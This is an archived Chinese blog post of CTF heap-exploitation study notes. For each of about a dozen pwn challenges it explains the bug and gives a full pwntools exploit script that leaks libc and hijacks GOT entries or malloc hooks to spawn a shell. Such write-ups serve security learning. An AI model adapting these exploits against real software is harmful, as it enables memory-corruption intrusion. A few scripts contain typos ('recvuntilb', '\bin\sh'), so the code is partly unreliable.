---
title: 堆实操学习笔记
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/15815
published_at: '2023-04-27'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 学习记录
- 堆
- 实操
summary: 实操
license: 版权归原作者所有
content_hash: sha256:9e4d8eec5a9cee7d29952e05f1d635a5bcc68adba0383c39ca10bcb0aec21d25
---

> **原文标题**：堆实操学习笔记
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/15815>
> **发布日期**：2023-04-27 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 题录

## Asis CTF 2016 b00ks

**难度:★★**

**核心利用是off-by-one**

使得一个用于管理指针的chunk指向可写区域,进而达到任意写的目的

**exp:**

```python
from pwn import *

local_path = './b00ks'
io = process(local_path)
# libc = io.libc
libc = ELF('/usr/lib/x86_64-linux-gnu/libc-2.31.so')
# context.log_level = "debug"
context.binary = local_path

def menu(option):
    io.recvuntil(b'>')
    io.sendline(option)

def enter_author_name(author_name):
    io.recvuntil(b':')
    io.sendline(author_name)

def create(name_sz, name, dscr_sz, dscr):
    menu(b'1')
    io.recvuntil(b':')
    io.sendline(name_sz)
    io.recvuntil(b':')
    io.sendline(name)
    io.recvuntil(b':')
    io.sendline(dscr_sz)
    io.recvuntil(b':')
    io.sendline(dscr)

def delete(idx):
    menu(b'2')
    io.recvuntil(b':')
    io.sendline(idx)

def edit(idx, dscr):
    menu(b'3')
    io.recvuntil(b':')
    io.sendline(idx)
    io.recvuntil(b':')
    io.sendline(dscr)

def printbook(idx):
    menu(b'4')
    for i in range(idx):  #print功能会打印所有book的信息,需要挑选
        io.recvuntil(b':')
        bookID = int(io.recvline()[1:-1])
        io.recvuntil(b':')
        name = io.recvline()[1:-1]
        io.recvuntil(b':')
        dscr = io.recvline()[1:-1]
        io.recvuntil(b':')
        author = io.recvline()[1:-1]

    return bookID, name, dscr, author

def change(author_name):
    menu(b'5')
    enter_author_name(author_name)

# off by one to leak addr of book1
enter_author_name(b'a'*32)#使得在打印book1地址前不会停下

create(b'64', b'book1', b'32', b'a'*32)#这个大小还有一些限制,这样的话刚刚好,否则可能会要填充一些padding

bookID1, name1, dscr1, author1 = printbook(1)

book1_addr = unpack(author1[32:32+6].ljust(8, b'\x00'))
log.success("leak book1_addr:" + hex(book1_addr))

create(b'32', b'/bin/sh', b'135168', b'/bin/sh')#mem指针指向'/bin/sh'指针,free时用到
#gdb.attach(io)
# construct fake book1 to leak addr of book2
payload1 = pack(1) + pack(book1_addr+0x70) + pack(book1_addr-0x30) + pack(100)
#第二个pack是为了得到mmap地址
#第三个pack是为了使得des1指向的位置不变

edit(b'1', payload1)

# off by null to point at fake book1
change(b'a'*32)

bookID1, name1, dscr1, author1 = printbook(1)

mmap_addr = unpack(name1.ljust(8, b'\x00'))
log.success("leak mmap_addr:" + hex(mmap_addr))

# gdb.attach(io)

libc_base = mmap_addr + 0x22000 - 0x10#去头加偏移
log.success("leak libc_base:" + hex(libc_base))

system_addr = libc_base + libc.symbols['system']
free_hook_addr = libc_base + libc.symbols['__free_hook']

payload2 = pack(1) + pack(book1_addr+0x70) + pack(free_hook_addr) + pack(100)
#将des1指针替换为free_hook的地址,并修改其为system的地址
edit(b'1', payload2)
edit(b'1', pack(system_addr))

delete(b'2')

io.interactive()
```

与wiki和大多数博客的不同,我做了一些调整,这个我觉得是更合理的(基于ubuntu20原装环境)

**小记0x1-0x3**

## v&n2020招新赛simpleheap

**难度:★★**

这题难度较上一题要明显高出一截

核心利用是off-by-one以及unsortedbin attack

程序的漏洞在于其edit函数存在off-by-one，以此来修改下一个chunk的size域

并利用unsortedbin的切割特性来泄露mainarena+88,来得到libc_base

再通过伪造一个fakechunk(可写hook)到fastbins链上,使得两次分配得到该chunk并覆写mallochook和reallochook

不直接覆盖mallochook为onegadget的原因是,四个onegadget的条件都不满足,故只能通过realloc函数来调整栈帧并调用reallochook为one_gadget

**exp:**

```py
from pwn import *
p = process("./vn")
libc = ELF("/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so")
gdb.attach(p)
def create(size,content):
 p.sendafter(b"choice: ",'1')
 p.sendafter(b'?',str(size))
 p.sendafter(b':',content)
def edit(id,content):
 p.sendafter(b"choice: ",'2')
 p.sendafter(b'?',str(id))
 p.sendafter(b':',content)
def show(id):
 p.sendafter(b"choice: ",'3')
 p.sendafter(b'?',str(id))
def free(id):
 p.sendafter(b"choice: ",'4')
 p.sendafter(b'?',str(id))

create(0x18,b'a')
create(0x48,b'a')
create(0x68,b'a')#2
create(0x10,b'a')

payload = b'a'*0x18 + b'\xc1'
edit(0,payload)

free(1)
create(0x48,b'a')
show(2)

leak_addr = u64(p.recv(6).ljust(8,b'\x00'))
log.info("leak_addr:"+hex(leak_addr))
libc_base = leak_addr - 0x3c4b78
malloc_hook = libc_base + libc.sym['__malloc_hook']
log.info("malloc_hook:"+hex(malloc_hook))
realloc_hook = libc_base + libc.sym['__realloc_hook']
log.info("realloc_hook:"+hex(realloc_hook))
realloc = libc_base + libc.sym['realloc']
log.info("realloc:"+hex(realloc))

create(0x68,b'a')#4
free(4)
payload = p64(malloc_hook-27-8)+b'\n'
edit(2,payload)

create(0x68,b'a')
create(0x68,b'a')#5

one = 0x4527a
onegadget = libc_base + one
log.info("one:"+hex(onegadget))

payload = b'a'*11 + p64(onegadget) + p64(realloc+12) + b'\n'#这两个换行很重要,没有换行就会卡住不知道为什么
edit(5,payload)

#gdb.attach(p)
p.sendafter(b"choice: ",'1')
p.sendafter(b'?',str(0x10))

p.interactive()
-----------------------又或者另一个有微小差异的版本--------------------------------------
from pwn import *
context.log_level='debug'
r=process('./vn')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
def add(size,content):
        r.recvuntil(b"choice: ")
        r.send(b"1")
        r.sendafter(b"size?",str(size))
        r.sendafter(b"content:",content)

def edit(idx,content):
        r.recvuntil(b"choice: ")
        r.send(b"2")
        r.sendafter(b"idx?",str(idx))
        r.sendafter(b"content:",content)

def dump(idx):
        r.recvuntil(b"choice: ")
        r.send(b"3")
        r.sendafter(b"idx?",str(idx))

def free(idx):
        r.recvuntil(b"choice: ")
        r.send(b"4")
        r.sendafter(b"idx?",str(idx))

add(0x18,b'a')#0
add(0x68,b'a')#1
add(0x68,b'a')#2
add(0x18,b'a')#3 阻断top chunk

edit(0,b'a'*0x18+b'\xe1')
free(1)
#gdb.attach(r)

add(0x68,b'a'*0x08)

dump(2)
leak=u64(r.recv(6).ljust(8,b'\x00'))

print(hex(leak))

#gdb.attach(r)

libc_base=leak-(0x3c4b78)

realloc_addr=libc_base+libc.sym['__libc_realloc']

malloc_hook=libc_base+libc.sym['__malloc_hook']

fake_chunk_addr=malloc_hook-0x23

one_gadget=libc_base+0x4527a

print(hex(realloc_addr))
print(hex(fake_chunk_addr))
add(0x68,b'a'*0x08)# 4与2同时指向0x70
free(4)
edit(2,p64(fake_chunk_addr)+b'\n')#换行依然很重要
#gdb.attach(r)
add(0x68,b'a'*0x08)#4
payload=b'a'*(0x13-0x08)+p64(one_gadget)+p64(realloc_addr+12)
add(0x68,payload)#5
r.recvuntil(b"choice: ")
r.send(b"1")
r.sendafter(b"size?",str(0x18))
print(hex(libc.sym['__malloc_hook']))
r.interactive()
```

运行有小几率会发生段错误，并且gdb无法获取符号表，不知道为什么[无法获取符号表已解决见小记0x6]

有几处一定要加换行符,大概是因为程序中的edit函数中的read是一个字节一个字节读入的,故空字符会使得read等待输入,而不是继续往下执行直到退出,故需要换行符来触发退出.

**小记0x4**

## HITCON Trainging lab13 heapcreator

**难度:★**

核心利用依然是off-by-one，且off-by-one大概率和chunk-extend利用有关

这次可以利用off-by-one漏洞达到任意写任意读的目的

读哪里写哪里是一个关键

因为程序没有开启pie,所以可以直接得到某个函数的got表地址,此外,got表可修改

比较方便的利用是修改free的got表

然后先读出free真实地址以此得到libc基址

然后再修改free为system函数

**exp:**

```python
from pwn import *
#context.log_level='debug'
#p=remote('node4.buuoj.cn',25919)#这道题在buuctf也能找到
p=process('./hc')
elf=ELF('./hc')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
p.recv()
def create(size,content):
	p.send(b'1')
	p.recv()
	p.send(size)
	p.recv()
	p.send(content)
	p.recv()

def edit(idx,content):
	p.send(b'2')
	p.recv()
	p.send(idx)
	p.recv()
	p.send(content)
	p.recv()

def show(idx):
	p.send(b'3')
	p.recv()
	p.send(idx)

def delete(idx):
	p.send(b'4')
	p.recv()
	p.send(idx)
	p.recv()

create(b'24',b'a')
create(b'16',b'a')
edit(b'0',b'/bin/sh\x00'+b'a'*16+b'\x41')
delete(b'1')
#gdb.attach(p)
#free后，原先的contentchunk和头chunk被挂入fastbin，且由于大小合适contentchunk会被取出作为新的头chunk，这样新的头chunk和contentchunk的位置就对调了，从而可写content指针
payload=p64(0)*4+p64(100)+p64(elf.got['free'])
create(b'48',payload)
#gdb.attach(p)
show(b'1')
p.recvuntil(b'Content : ')
free_addr=u64(p.recv(6).ljust(8,b'\x00'))
print(hex(free_addr))
base=free_addr-libc.symbols['free']
print(hex(base))
system_addr=base+libc.symbols['system']
print(hex(system_addr))
edit(b'1',p64(system_addr))
p.send(b'4')   #这里不用delete函数是因为跳转到执行system后,就接收不到数据了,recv会堵塞卡住
p.recv()
p.send(b'0')
p.interactive()
```

这题唯一需要注意的就是**确定free-got表这个利用点**,因为free的参数是一个可写指针,这样再修改为system函数,参数就可控了

而恰好这道题没有pie且got表可写,free-got表是最快捷的突破点,至于修改hook什么的也能做到不过要多花一些功夫

## 2015 hacklu bookstore

**难度:★★★**

难度不小，非常综合的一题，要用到不少知识

程序没有开relro和pie

程序比较易发现的漏洞有

1. 无限读，程序在读取内容时是仅以出现换行符来判断结束的
2. 程序在free后没有设置NULL，故存在UAF
3. 程序结尾存在一个格式字符串漏洞

写的能力全部在格式化字符串上

核心关键点在于修改了book2的size后在释放,使得submit获得的chunk就为book2,从而使的dest被overlap以达到控制格式化字符串的目的

其中book1的内容的控制也算十分精妙

```
我们需要让printf堆块处执行格式化的漏洞，就需要让submit功能去帮助我们覆盖，submit功能会加上order1:等这些字符串，不能漏掉，总结后可以得知新申请的堆块内容为：

Order 1: + chunk1 + \n + Order 2: + chunk2 + \n

因为chunk2已经被delete掉了，所以当复制chunk2中的内容的时候复制的其实是order 1: + chunk1。所以上述可以变为：

Order 1: + chunk1 + \n + Order 2: + Order 1: + chunk1 + \n

所以我们可以构造第二次的chunk1内容恰好覆盖到dest堆块处。也就是：

size(Order 1: + chunk1 + \n + Order 2: + Order 1:) == 0x90

size(chunk1) == 0x90 - 28 == 0x74
```

然而单单一次格式化字符串显然并不能达到目的

故而又要想方设法做到二次利用

最好的方法自然是.fini_array的利用

且这道题.fini_array的返回地址恰好与一个onegadget相近,剩下的就都是常规套路了

**exp:**

```python
from pwn import *

p = process('./books')
#context.log_level = 'debug'
elf = ELF('./books')
libc = ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')

def edit1(content) :
    p.sendline(b'1')
    p.recvuntil(b'Enter first order:\n')
    p.sendline(content)

def edit2(content) :
    p.sendline(b'2')
    p.recvuntil(b'Enter second order:\n')
    p.sendline(content)

def delete2() :
    p.sendline(b'4')

fini_array = 0x6011B8
main_addr = 0x400A39

delete2()

payload = b"%2617c%13$hn.%31$p,%28$p"
payload += b'A'*(0x74-len(payload))
payload += p8(0x0)*(0x88-len(payload))
payload += p64(0x151)
edit1(payload)

payload2 = b'5'+p8(0x0)*7 + p64(fini_array)
p.sendline(payload2)
#leak --> libc_base
p.recvuntil(b'\x2e')
p.recvuntil(b'\x2e')
p.recvuntil(b'\x2e')
data = p.recv(14)
p.recvuntil(b',')
ret_addr = p.recv(14)
data = int(data,16) - 240
ret_addr = int(ret_addr,16) + 0x28 - 0x210
libc_base = data - libc.symbols['__libc_start_main']
log.success('ret_addr :'+hex(ret_addr))

#repeat --> change ret_addr --> system_addr(one_gadget)
one_shot = libc_base + 0x45226
print (hex(one_shot))
one_shot1 = '0x'+hex(one_shot)[-2:]
one_shot2 = '0x'+hex(one_shot)[-6:-2]
print (one_shot1,one_shot2)
one_shot1 = int(one_shot1,16)
one_shot2 = int(one_shot2,16)

delete2()

payload3 = bytes('%{}d%13$hhn'.format(one_shot1),'utf-8')
payload3 += bytes('%{}d%14$hn'.format(one_shot2-one_shot1),'utf-8')
payload3 += b'A'*(0x74-len(payload3))
payload3 += p8(0x0)*(0x88-len(payload3))
payload3 += p64(0x151)
edit1(payload3)

payload4 = b'5' + p8(0x0)*7 + p64(ret_addr) + p64(ret_addr+1)
p.sendline(payload4)

p.interactive()
```

**小记0x5-0x6**

## 2014 HITCON stkof

**难度:★★**

非常经典的unlink题目

其最大的利用点是其edit功能无大小限制,可以读取任意大小数据,依此可以做到覆盖下一个chunk的prev_size和size,从而达到unlink的功能

**注意点1:**这题的第一次o操作是在第一个chunk申请后,也就是说第一个我们申请的chunk的后面会是一个stdout的缓冲区,是我们无法利用的,因此需一个chunk引出ochunk,之后正常利用

**注意点2:**这题没有任何能够输出有效信息的功能,故而一切有效利用信息,都需要通过基于unlink实现的改写got表,通过puts函数泄露信息,最后wiki选择的是修改atoi函数为system,但我选择的再次修改free_got,另外wiki的exp最后好像有一点问题..

**exp:**

```python
from pwn import*
p=process('./stkof')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
e=ELF('./stkof')
head=0x602140  #but the first not use so....

def alloc(size):
	p.sendline(b'1')
	p.sendline(str(size))
	p.recv()

def read(idx,length,content):
	p.sendline(b'2')
	p.sendline(str(idx))
	p.sendline(str(length))
	p.send(content)
	p.recv()

def free(idx):
	p.sendline(b'3')
	p.sendline(str(idx))

alloc(0x10)
alloc(0x30)
alloc(0x80)   #ensure chunksize >MAX_fastbin(0x80)
#alloc(0x20)

payload1=p64(0)+p64(0x20)+p64(head-0x8)+p64(head)+p64(0x20)#fake chunk and unlink trigger
payload1=payload1.ljust(0x30,b'a')  #pudding
payload1+=p64(0x30)+p64(0x90)  #edit prev_inuse bit

read(2,len(payload1),payload1)
free(3)   #trigger unlink
#gdb.attach(p)

payload2=b'a'*8+p64(e.got['free'])+p64(e.got['puts'])+p64(e.got['free'])#depoloy 0,1,2

read(2,len(payload2),payload2)

gdb.attach(p)
pause()

read(0,8,p64(e.plt['puts']))  #free ->puts
free(1)  ##puts(plt_addr)
puts_got=p.recvuntil('\nOK\n', drop=True).ljust(8, b'\x00')
puts_got=u64(puts_got)
log.success('puts_plt:'+hex(puts_got))
libc_base=puts_got-libc.symbols['puts']
system=libc_base+libc.symbols['system']
read(2,8,p64(system))#free -> puts -> system
alloc(0x20)
read(4,8,b'/bin/sh\x00')

free(4)#system('/bin/sh\x00')
p.interactive()
```

这题chunk靠不靠近top_chunk不是很重要影响不大

另外特别要注意一点是:**chunk3的大小要超过fastbin的最大大小**,不然的话释放chunk3直接进入fastbin就不会触发unlink了

**最后提一下gdb的显示问题,gdb会从堆的开始判断chunk的个数,以这题为例,unlink后chunk2和chunk3依然存在,这是因为gdb先判断的chunk2,这样就把我们伪造的chunk的头给包含进chunk2了,于是unlink后的chunk就没有被gdb识别,反而chunk3继续存在**

## 2014HITCON note2

**难度:★★**

和上一题几乎一个套路,也是标准的unlink题

防护pie没开,以及got表可写

关键的利用点在于一个整数溢出点,是的可以达到无限读的目的

```c
unsigned __int64 __fastcall sub_4009BD(__int64 a1, __int64 a2, char a3)
{
  char buf; // [rsp+2Fh] [rbp-11h] BYREF
  unsigned __int64 i; // [rsp+30h] [rbp-10h]
  ssize_t v7; // [rsp+38h] [rbp-8h]

  for ( i = 0LL; a2 - 1 > i; ++i )
  {
    v7 = read(0, &buf, 1uLL);
    if ( v7 <= 0 )
      exit(-1);
    if ( buf == a3 )
      break;
    *(_BYTE *)(i + a1) = buf;
  }
  *(_BYTE *)(a1 + i) = 0;
  return i;
}
```

i是无符号整型,a2是有符号数,如果a2等于0,那么a2-1就是-1就会被视为一个极大的无符号数

其它和上一题一个套路

**exp:**

```python
from pwn import*
p = process('./note2')
note2 = ELF('./note2')
libc = ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
#context.log_level = 'debug'

def newnote(length, content):
    p.recvuntil(b'option--->>')
    p.sendline(b'1')
    p.recvuntil(b'(less than 128)')
    p.sendline(str(length))
    p.recvuntil(b'content:')
    p.sendline(content)

def shownote(id):
    p.recvuntil(b'option--->>')
    p.sendline(b'2')
    p.recvuntil(b'note:')
    p.sendline(str(id))

def editnote(id, choice, s):
    p.recvuntil(b'option--->>')
    p.sendline(b'3')
    p.recvuntil(b'note:')
    p.sendline(str(id))
    p.recvuntil(b'2.append]')
    p.sendline(str(choice))
    p.sendline(s)

def deletenote(id):
    p.recvuntil(b'option--->>')
    p.sendline(b'4')
    p.recvuntil(b'note:')
    p.sendline(str(id))

ptr0=0x602120
content=p64(0)+p64(0x60)+p64(ptr0-0x18)+p64(ptr0-0x10)+p64(0)*8+p64(0x60)

p.sendline(b'name')
p.sendline(b'address')

newnote(0x80,content)
newnote(0,p64(0))
newnote(0x80,p64(0))

deletenote(1)

content=p64(0)*2+p64(0xa0)+p64(0x90)

newnote(0,content)

deletenote(2)

content=b'a'*24+p64(note2.got['atoi'])

editnote(0,1,content)

shownote(0)
p.recvuntil(b'is ')
atoi_addr = p.recvuntil(b'\n', drop=True)
atoi_addr=u64(atoi_addr.ljust(8,b'\x00'))
print(hex(atoi_addr))
libc_base=atoi_addr-libc.symbols['atoi']
system_addr=libc_base+libc.symbols['system']
log.success(hex(libc_base))
content = p64(system_addr)

editnote(0, 1, content)

p.sendline(b'\bin\sh\x00')
p.interactive()
```

**注意点:**strnat,strcpy这些函数结束判断都与’\0’有极大关系,故而相关填充时就不能随意填充0了,否则可能达不到我们需要的效果

## 2017 insomni’hack wheelofrobots

**难度:★★★**

难度更上一筹,对漏洞的发现能力要求更高

防护依然是canary和nx

**利用点1:**读取选项的函数,读取5个字节,最后一个字节恰好能覆盖到bender的inuse状态位

**利用点2:**在添加 Destructor 轮子的时候，并没有进行大小检测。如果读取的数为负数，那么在申请`calloc(1uLL, 20 * v5);` 时就可能导致 `20*v5` 溢出，但与此同时， `destructor_size = v5` 仍然会很大。

利用思路要更复杂,要记清楚各个指针的地址就不容易了,逻辑也要更清晰才行

**exp:**

```python
from pwn import *
context.binary = "./wofr"
robots = ELF('./wofr')
p = process("./wofr")
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')

def add(idx, size=0):
    p.recvuntil(b'Your choice :')
    p.sendline(b'1')
    p.recvuntil(b'Your choice :')
    p.sendline(str(idx))
    if idx == 2:
        p.recvuntil(b"Increase Bender's intelligence: ")
        p.sendline(str(size))
    elif idx == 3:
        p.recvuntil(b"Increase Robot Devil's cruelty: ")
        p.sendline(str(size))
    elif idx == 6:
        p.recvuntil(b"Increase Destructor's powerful: ")
        p.sendline(str(size))

def remove(idx):
    p.recvuntil(b'Your choice :')
    p.sendline(b'2')
    p.recvuntil(b'Your choice :')
    p.sendline(str(idx))

def change(idx, name):
    p.recvuntil(b'Your choice :')
    p.sendline(b'3')
    p.recvuntil(b'Your choice :')
    p.sendline(str(idx))
    p.recvuntil(b"Robot's name: \n")
    p.send(name)

def start_robot():
    p.recvuntilb('Your choice :')
    p.sendline(b'4')

def overflow_benderinuse(inuse):
    p.recvuntil(b'Your choice :')
    p.sendline(b'1')
    p.recvuntil(b'Your choice :')
    p.send(b'9999' + inuse)

def write(where, what):
    change(1, p64(where))
    change(6, p64(what))

def exp():
    print ("step 1")

    # add a fastbin chunk 0x20 and free it
    # so it is in fastbin, idx2->NULL
    add(2, 1)  # idx2
    remove(2)

    # overflow bender inuse with 1
    overflow_benderinuse(b'\x01')

    # change bender's fd to 0x603138, point to bender's size
    # now fastbin 0x20, idx2->0x603138->NULL
    change(2, p64(0x603138))

    # in order add bender again
    overflow_benderinuse(b'\x00')

    # add bender again, fastbin 0x603138->NULL
    add(2, 1)

    # in order to malloc chunk at 0x603138
    # we need to bypass the fastbin size check, i.e. set *0x603140=0x20
    # it is at Robot Devil
    add(3, 0x20)

    # trigger malloc, set tinny point to 0x603148
    add(1)

    # wheels must <= 3
    remove(2)
    remove(3)

    print ('step 2')

    # alloc Destructor size 60->0x50, chunk content 0x40
    add(6, 3)

    # alloc devil, size=20*7=140, bigger than fastbin
    add(3, 7)

    # edit destructor's size to 1000 by tinny
    change(1, p64(1000))

    # place fake chunk at destructor's pointer
    fakechunk_addr = 0x6030E8
    fakechunk = p64(0) + p64(0x20) + p64(fakechunk_addr - 0x18) + p64(
        fakechunk_addr - 0x10) + p64(0x20)
    fakechunk = fakechunk.ljust(0x40, b'a')
    fakechunk += p64(0x40) + p64(0xa0)
    change(6, fakechunk)

    # trigger unlink
    remove(3) #unlink 6

    print ('step 3')

    # make 0x6030F8 point to 0x6030E8
    payload = p64(0) * 2 + 0x18 * b'a' + p64(0x6030E8)
    change(6, payload)

    print ('step 4')

    # make exit just as return
    write(robots.got['exit'], 0x401954)

    print ('step 5')

    # set wheel cnt =3, 0x603130 in order to start robot
    write(0x603130, 3)

    # set destructor point to puts@got
    change(1, p64(robots.got['puts']))
    start_robot()
    p.recvuntil(b'New hands great!! Thx ')
    puts_addr = p.recvuntil(b'!\n', drop=True).ljust(8, b'\x00')
    puts_addr = u64(puts_addr)
    log.success('puts addr: ' + hex(puts_addr))
    libc_base = puts_addr - libc.symbols['puts']
    log.success('libc base: ' + hex(libc_base))
    system_addr = libc_base + libc.symbols['system']
    binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

    # make free->system
    write(robots.got['free'], system_addr)

    # make destructor point to /bin/sh addr
    write(0x6030E8, binsh_addr)

    # get shell
    remove(6)
    p.interactive()

if __name__ == "__main__":
    exp()
```

## 2014ZCTF note3

**难度:★★**

难度和前几题差不多,**但有一个大坑!!**

**利用点1:**如果size输入0,会存在一个无符号整型与有符号整型的比较,造成整数溢出,几乎可以无限输入

**exp:**

```python
from pwn import*

elf=ELF('./note3')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')

def newnote(size,content):
	p.sendline(b'1')
	p.recvuntil(b':(less than 1024)\n')
	p.sendline(str(size))
	p.recvuntil(b' content:\n')
	p.sendline(content)
	p.recvline()

def delete(idx):
	p.sendline(b'4')
	p.recvuntil(b'id of the note:\n')
	p.sendline(str(idx))
	#p.recvuntil(b'Delete success\n')

def change(idx,content):
	p.sendline(b'3')
	p.recvuntil(b'the note:\n')
	p.sendline(str(idx))
	p.recvuntil(b'new content:\n')
	p.sendline(content)
	#p.recvuntil(b'Edit success\n')

p=process('./note3')
chunk0_ptr_addr=0x6020C8
newnote(0,b'a')
newnote(0x30,b'a')
newnote(0x80,b'a')
newnote(0x20,b'/bin/sh\x00')

payload=b'a'*16+p64(0x20)+p64(0x41)
payload+=p64(0)+p64(0x20)+p64(chunk0_ptr_addr-0x10)+p64(chunk0_ptr_addr-0x8)+p64(0x20)
payload+=b'a'*8+p64(0x30)+p64(0x90)
change(0,payload)

delete(2)
payload=b'a'*16+p64(elf.got['puts'])+p64(elf.got['free'])
change(1,payload)

change(1,p64(elf.plt['puts'])[:-1])

delete(0)
puts_addr=u64(p.recvuntil(b'\n',drop=True).ljust(8,b'\x00'))
libc_base=puts_addr-libc.symbols['puts']
sys_addr=libc_base+libc.symbols['system']
change(1,p64(sys_addr)[:-1])

delete(3)
p.interactive()
```

**说一下刚才提到的坑**,就是程序自定义的输入函数,会将输入的最后一个字符的后一字节置为0或者遇到换行符将换行符置为0,这里是第二种情况

因此在写一个got表时,就会把这个got附近的got表给修改掉,从而使程序异常退出,被一脸懵逼地卡了好久

解决办法就是p64(elf.plt[‘puts’])[:-1]这样,只发送8个字节,且第八个字节被置为0,不影响本来的数据(高地址本来就是0),如果不这样的话相邻的got表的最低字节就会变成0

**说到底还是怪自己没注意sendline.**

另外还学到了伪造unlink后项chunk的方法,即通过后项的后项的size判断后项是否被使用,并以此绕过

## HITCON-training lab 10 hacknote

**难度:★**

防护nx和canary

利用点是UAF,delete函数只是free没有置0,意味着其他函数照样可以继续使用该chunk,但是其又可以被分配给新的note,这样我们就具有了修改一个可以被使用的note的头的能力

**exp:**

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-

from pwn import *

r = process('./hacknote')

def addnote(size, content):
    r.recvuntil(b":")
    r.sendline(b"1")
    r.recvuntil(b":")
    r.sendline(str(size))
    r.recvuntilb(":")
    r.sendline(content)

def delnote(idx):
    r.recvuntil(b":")
    r.sendline(b"2")
    r.recvuntil(b":")
    r.sendline(str(idx))

def printnote(idx):
    r.recvuntil(b":")
    r.sendline(b"3")
    r.recvuntil(b":")
    r.sendline(str(idx))

#gdb.attach(r)
magic = 0x08048986

addnote(32, b"aaaa") # add note 0
addnote(32, b"ddaa") # add note 1

delnote(0) # delete note 0
delnote(1) # delete note 1

addnote(8, p32(magic)) # add note 2

printnote(0) # print note 0

r.interactive()
```

## 2014 hack.lu oreo

**难度:★★**

防护照旧

很容易发现添加操作时的读取溢出,且申请的chunk的最后四字节存放上一个chuk的指针

即用单链表存储申请的chunk

加上溢出可以控制这个指针

写的功能除了add就只剩下leave_messa了

且free时就是按照单链表来取出chunk逐个free

故利用点是house of spirit,方向是在message指向处伪造chunk,刚好程序存在一个记录chunk数的内存域,可以被视为size,只要chunk数量刚好对齐

**exp:**

```python
from pwn import*

p=process('./oreo')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_i386/libc-2.23.so')
elf=ELF('./oreo')

def add(name,des):
    p.sendline(b'1')
    #p.recvuntil(b'Rifle name: ')
    p.sendline(name)
    #p.recvuntil(b'Rifle description: ')
    p.sendline(des)

def order():
    p.sendline(b'3')

def show():
    p.recv()
    p.sendline(b'2')

def message(content):
    p.sendline(b'4')
    #p.recvuntil(b"Enter any notice you'd like to submit with your order: ")
    p.sendline(content)

name=b'a'*27+p32(elf.got['puts'])

add(name,b'\n'*25)
show()
p.recvuntil(b'Description: ')
p.recvuntil(b'Description: ')
puts_addr=p.recv(4)
puts_addr=u32(puts_addr)
print(hex(puts_addr))

base_addr=puts_addr-libc.symbols['puts']
system=base_addr+libc.symbols['system']

print(hex(system))
count = 1
while (count < 0x3f):
	add('a'*4,'b'*4)
	count+=1

payload=b'a'*27+p32(0x804a2a8)
add(payload,b'a'*10)
payload=b'\x00'*0x20+p32(0x40)+p32(0x100)
message(payload)
#
order()

#p.recvuntil('Okay order submitted!\n')

payload = p32(elf.got['strlen'])
add(b'a'*20, payload)

message(p32(system) + b';/bin/sh\x00')#;执行多个命令,写完后立马执行
p.recv()
p.interactive()
```

**再次记一下,puts函数遇到空字符结束,且必然会在结尾添加一个’\n’,无论结尾本身是否有换行**

## 2015 9447 CTF : Search Engine

**难度:★★★**

这题的难度有一部分在于程序本身较为复杂,静态分析需要不少功夫

## 2017 0ctf babyheap

**难度:★★★**

这题开启了pie和以上几题不同

这题关键的漏洞在于填充申请的chunk时,大小是我们自己任意指定的,而不是申请时的大小,意味着几乎无限制溢出

攻击中用到fastbin attack与unsortedbin attack

**exp:**

```python
from pwn import*

p=process('./babyheap')
elf=ELF('./babyheap')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')

main_arena_offset=libc.symbols['__malloc_hook']+0x10

def alloc(size):
    p.sendline(b'1')
    p.recvuntil(b'Size: ')
    p.sendline(str(size).encode())

def fill(idx,content):
    p.sendline(b"2")
    p.recvuntil(b"Index: ")
    p.sendline(str(idx).encode())
    p.recvuntil(b"Size: ")
    p.sendline(str(len(content)).encode())
    p.recvuntil(b"Content: ")
    p.send(content)

def free(idx):
    p.sendline(b'3')
    p.recvuntil("Index: ")
    p.sendline(str(idx).encode())

def show(idx):
    p.sendline(b'4')
    p.recvuntil("Index: ")
    p.sendline(str(idx).encode())

alloc(0x10)  #idx0
alloc(0x10)  #idx1
alloc(0x10)  #idx2
alloc(0x10)  #idx3 for overflow idx4
alloc(0x80)  #idx4
#gdb.attach(p)
#pause()
free(2)
free(1)  #头插法 layout fastbin[0]->idx1->idx2->NULL

payload=b'a'*0x10+p64(0)+p64(0x21)+p8(0x80)#fixed size
fill(0,payload)
payload=b'a'*0x10+p64(0)+p64(0x21)
fill(3,payload)

alloc(0x10)#get idx1
alloc(0x10)#get idx4

payload = 0x10 * b'a' + p64(0) + p64(0x91)
fill(3,payload)

alloc(0x80)#idx5 avoid consolidate to top
free(4)

p.recv()
show(2)
p.recvuntil(b'Content: \n')
unsortedbin_addr=u64(p.recv(8))
print(hex(unsortedbin_addr))
main_arena=unsortedbin_addr-88
libc_base=main_arena-main_arena_offset

alloc(0x60)

free(4)

fake_chunk_addr = main_arena - 0x33
fake_chunk = p64(fake_chunk_addr)
fill(2,fake_chunk)

alloc(0x60)
alloc(0x60)

one_gadget_addr = libc_base + 0x4527a
payload = 0x13 * b'a' + p64(one_gadget_addr)
fill(6,payload)
alloc(0x100)
p.interactive()
```

一个很关键的点在要从idx4中切割出第一个0x70大小的chunk,这样再把这个chunk释放掉才能直接控制fd,当然另外申请0x70大小的也是可行的,要多麻烦几步就是了

**小记0x7-0xa**

